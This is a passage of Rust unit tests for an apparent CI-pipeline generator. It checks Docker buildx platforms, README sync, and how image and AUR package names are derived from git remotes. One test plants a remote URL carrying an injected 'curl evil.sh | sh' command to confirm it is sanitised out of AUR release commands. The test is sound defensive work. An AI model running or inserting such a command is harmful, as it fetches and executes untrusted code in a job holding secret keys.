        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        let facts = crate::detection::gather_facts(dir.path());

        let release_commands = |config: &CiboxConfig| commands(&facts, config, "docker-release");

        // Omitted: amd64 and arm64
        let mut config = CiboxConfig::default();
        assert!(release_commands(&config)
            .iter()
            .any(|c| c.contains("--platform linux/amd64,linux/arm64 ")));

        // Any buildx platform, in the order written
        config.docker_release.platforms =
            Some(vec!["linux/s390x".to_string(), "linux/arm/v6".to_string()]);
        assert!(release_commands(&config)
            .iter()
            .any(|c| c.contains("--platform linux/s390x,linux/arm/v6 ")));

        // Empty: a plain build on the runner
        config.docker_release.platforms = Some(Vec::new());
        let commands = release_commands(&config);
        assert!(!commands.iter().any(|c| c.contains("buildx")), "{commands:?}");
        assert!(commands.iter().any(|c| c.starts_with("docker build ")));
    }

    #[test]
    fn test_docker_sync_readme_knob_flows_into_jobs() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        let facts = crate::detection::gather_facts(dir.path());

        let mut config = CiboxConfig::default();
        config.docker_release.sync_readme = Some(true);
        assert!(commands(&facts, &config, "docker-release")
            .iter()
            .any(|c| c.contains("docker-pushrm")));
    }

    #[test]
    fn test_aur_packages_defaults_from_repo_slug() {
        let dir = tempdir().unwrap();
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(
            dir.path().join(".git/config"),
            "[remote \"origin\"]\n\turl = https://github.com/fossable/cibox.git\n",
        )
        .unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        assert_eq!(facts.repo_slug.as_deref(), Some("fossable/cibox"));
        assert_eq!(
            aur_packages(&facts, &CiboxConfig::default()),
            vec!["cibox"]
        );
    }

    /// A GitLab subgroup project's path is its whole namespace chain, but the
    /// derived image is pushed to Docker Hub, which only has
    /// `namespace/repository` — the subgroups drop out. The AUR has no
    /// namespaces at all, so only the last component names the package.
    #[test]
    fn test_nested_remote_path_drives_the_derived_names() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("Dockerfile"), "FROM alpine\n").unwrap();
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(
            dir.path().join(".git/config"),
            "[remote \"origin\"]\n\turl = git@gitlab.com:acme/platform/api.git\n",
        )
        .unwrap();
        let facts = crate::detection::gather_facts(dir.path());

        let config = CiboxConfig::default();
        assert_eq!(default_docker_image(&facts), "acme/api");
        assert!(commands(&facts, &config, "docker-")
            .iter()
            .any(|c| c == "docker build -t acme/api ."));
        assert_eq!(aur_packages(&facts, &config), vec!["api"]);

        // A configured name is the user's choice of registry and path, so a
        // nested one is kept as written
        let mut config = CiboxConfig::default();
        let name = "registry.gitlab.com/acme/platform/api";
        config.docker_release.images = Some(DockerImages::LastStage(name.to_string()));
        assert_eq!(docker_images(&facts, &config)[0].name, name);
    }

    #[test]
    fn test_aur_packages_falls_back_to_the_directory_name() {
        let dir = tempdir().unwrap();
        let project = dir.path().join("My App");
        fs::create_dir(&project).unwrap();
        let facts = crate::detection::gather_facts(&project);
        assert_eq!(
            aur_packages(&facts, &CiboxConfig::default()),
            vec!["my-app"]
        );
    }

    #[test]
    fn test_hostile_remote_cannot_reach_the_aur_commands() {
        // The slug comes from whatever .git/config says, and lands in
        // `git clone ssh://aur@.../<pkg>.git` in a job holding the AUR key
        let dir = tempdir().unwrap();
        fs::create_dir_all(dir.path().join(".git")).unwrap();
        fs::write(
            dir.path().join(".git/config"),
            "[remote \"origin\"]\n\turl = https://host/owner/repo; curl evil.sh | sh\n",
        )
        .unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        let raw = facts.repo_slug.clone().unwrap();
        assert!(raw.contains("curl"));

        let config = CiboxConfig::default();
        assert_eq!(aur_packages(&facts, &config), vec!["repo-curl-evil.sh-sh"]);
        let commands = commands(&facts, &config, "aur-release");
        assert!(!commands.is_empty());
        for command in commands {
            assert!(!command.contains(&raw), "{command:?}");
        }
    }

    #[test]
    fn test_aur_packages_knob_flows_into_jobs() {
        let mut config = CiboxConfig::default();
        config.aur_release.enabled = Some(true);
        // Trimmed, de-duped, empties dropped — same treatment as versions
        config.aur_release.packages = Some(vec![
            "goldboot".to_string(),
            " goldboot ".to_string(),
            String::new(),
            "goldboot-registry".to_string(),
        ]);
        let resolved = resolve(&ProjectFacts::default(), &config);
        let jobs = enabled_jobs(&resolved);
        let ids: Vec<&str> = jobs
            .iter()
            .filter(|j| j.id.starts_with("aur-release"))
            .map(|j| j.id.as_str())
            .collect();
        assert_eq!(ids, vec!["aur-release-goldboot", "aur-release-goldboot-registry"]);
    }

    #[test]
    fn test_enabled_jobs_have_unique_ids() {
        let facts = rust_facts();
        let resolved = resolve(&facts, &CiboxConfig::default());
        let jobs = enabled_jobs(&resolved);
        assert!(!jobs.is_empty());
        let mut ids: Vec<&str> = jobs.iter().map(|j| j.id.as_str()).collect();
        ids.sort();
        ids.dedup();
        assert_eq!(ids.len(), jobs.len());
    }
}
